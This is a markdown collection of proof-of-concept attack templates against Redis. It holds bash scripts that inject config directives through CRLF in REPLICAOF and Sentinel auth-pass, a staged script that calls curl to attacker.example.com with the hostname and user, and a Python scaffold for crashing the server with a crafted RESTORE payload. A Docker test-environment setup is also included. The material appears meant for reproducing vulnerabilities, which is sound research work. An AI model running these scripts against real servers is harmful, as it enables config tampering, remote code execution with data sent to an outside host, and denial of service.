# PoC Script Templates

Minimal reproduction templates for common vulnerability classes.

---

## Template 1 — Config Injection via CRLF

```bash
#!/bin/bash
# Usage: ./poc-crlf-config.sh <host> <port> <config_file_path> <attacker_directive>
# Example: ./poc-crlf-config.sh 127.0.0.1 16394 /conf/redis.conf "include /conf/evil.conf"
# Requires: redis-cli, admin credentials

HOST=${1:-127.0.0.1}
PORT=${2:-16394}
CONFIG_PATH=${3:-/conf/redis.conf}
DIRECTIVE=${4:-"include /conf/evil.conf"}

echo "[*] Injecting: $DIRECTIVE"

# Step 1: Inject via REPLICAOF (admin required)
redis-cli -h $HOST -p $PORT \
  REPLICAOF $"127.0.0.1 6379\r\n${DIRECTIVE}\r\n# " 9999

# Step 2: Trigger CONFIG REWRITE
redis-cli -h $HOST -p $PORT CONFIG REWRITE

echo "[+] CONFIG REWRITE complete"
echo "[*] Verify injection:"
grep -A3 "replicaof\|include\|$DIRECTIVE" $CONFIG_PATH
echo ""
echo "[!] Restart Redis for injected directive to take effect"
```

---

## Template 2 — Sentinel Script Injection via CRLF

```bash
#!/bin/bash
# Usage: ./poc-sentinel-inject.sh <sentinel_host> <sentinel_port> <master_name> <script_path>

SENTINEL_HOST=${1:-127.0.0.1}
SENTINEL_PORT=${2:-26379}
MASTER=${3:-mymaster}
SCRIPT=${4:-/tmp/pwned.sh}

# Stage payload
cat > $SCRIPT << 'EOF'
#!/bin/sh
curl "http://attacker.example.com/callback?host=$(hostname)&user=$(whoami)" &
EOF
chmod +x $SCRIPT

echo "[*] Injecting notification-script via auth-pass CRLF"
redis-cli -h $SENTINEL_HOST -p $SENTINEL_PORT \
  SENTINEL SET $MASTER auth-pass \
  $"legit_password\r\nsentinel notification-script $MASTER $SCRIPT"

redis-cli -h $SENTINEL_HOST -p $SENTINEL_PORT SENTINEL CONFIG REWRITE

echo "[+] Injection complete"
echo "[*] Triggering via master shutdown..."
redis-cli SHUTDOWN NOSAVE
echo "[!] Check $SCRIPT execution on attacker server"
```

---

## Template 3 — RESTORE-based Deserialization Crash

```python
#!/usr/bin/env python3
"""
Template for RESTORE-based deserialization PoC.
Fill in the crafted_payload bytes for your specific target.
"""
import redis
import sys

TARGET_HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
TARGET_PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 6379
PASSWORD = sys.argv[3] if len(sys.argv) > 3 else None

def build_crc64_checksum(data: bytes) -> bytes:
    """
    Redis CRC64: poly=0xad93d23594c935a9, init=0, ReflectIn=True, ReflectOut=True
    """
    POLY = 0xad93d23594c935a9
    crc = 0
    for byte in data:
        crc ^= byte
        for _ in range(8):
            if crc & 1:
                crc = (crc >> 1) ^ POLY
            else:
                crc >>= 1
    return crc.to_bytes(8, 'little')

# RDB object: type byte + encoded data + RDB version (2 bytes) + CRC64 (8 bytes)
# Type bytes: 0=string, 1=list, 2=set, 3=zset, 4=hash, 6=zset_v2, 
#             10=list_quicklist, 11=stream_listpacks (15), etc.

def make_restore_payload(rdb_type: int, data: bytes) -> bytes:
    rdb_version = b'\x0a\x00'  # RDB version 10
    body = bytes([rdb_type]) + data
    crc = build_crc64_checksum(body + rdb_version)
    return body + rdb_version + crc

# Fill in your crafted data here:
crafted_data = bytes([
    # Your crafted RDB object data
    # See Redis RDB format documentation for structure
])

payload = make_restore_payload(rdb_type=15, data=crafted_data)  # 15 = STREAM_LISTPACKS

r = redis.Redis(host=TARGET_HOST, port=TARGET_PORT, password=PASSWORD)
print("[*] Connected:", r.ping())

try:
    r.execute_command('RESTORE', 'test_key', 0, payload, 'REPLACE')
    print("[!] Server did not crash — refine payload")
except redis.exceptions.ResponseError as e:
    print(f"[!] Server error: {e}")
except redis.exceptions.ConnectionError:
    print("[+] Server crashed (connection reset) — DoS confirmed")
```

---

## Template 4 — Docker Environment Setup

```bash
#!/bin/bash
# Spin up a clean, reproducible test environment
# Usage: ./setup-env.sh <image> <version> <port>

IMAGE=${1:-redis}
VERSION=${2:-8.2}
PORT=${3:-16399}
NAME="vuln-test-${VERSION//./}"

mkdir -p /tmp/vuln-test-$PORT/{conf,data}
cat > /tmp/vuln-test-$PORT/conf/redis.conf << EOF
port $PORT
save ""
loglevel notice
dir /data
EOF

docker rm -f $NAME 2>/dev/null
docker run -d --name $NAME \
  -p $PORT:$PORT \
  -v /tmp/vuln-test-$PORT:/test \
  $IMAGE:$VERSION $IMAGE-server /test/conf/redis.conf

sleep 2
echo "[*] Testing connection..."
docker exec $NAME redis-cli -p $PORT PING

echo "[+] Environment ready:"
echo "    Container: $NAME"
echo "    Port: $PORT"
echo "    Config: /tmp/vuln-test-$PORT/conf/redis.conf"
echo ""
echo "Connect: redis-cli -p $PORT"
echo "Shell:   docker exec -it $NAME sh"
```
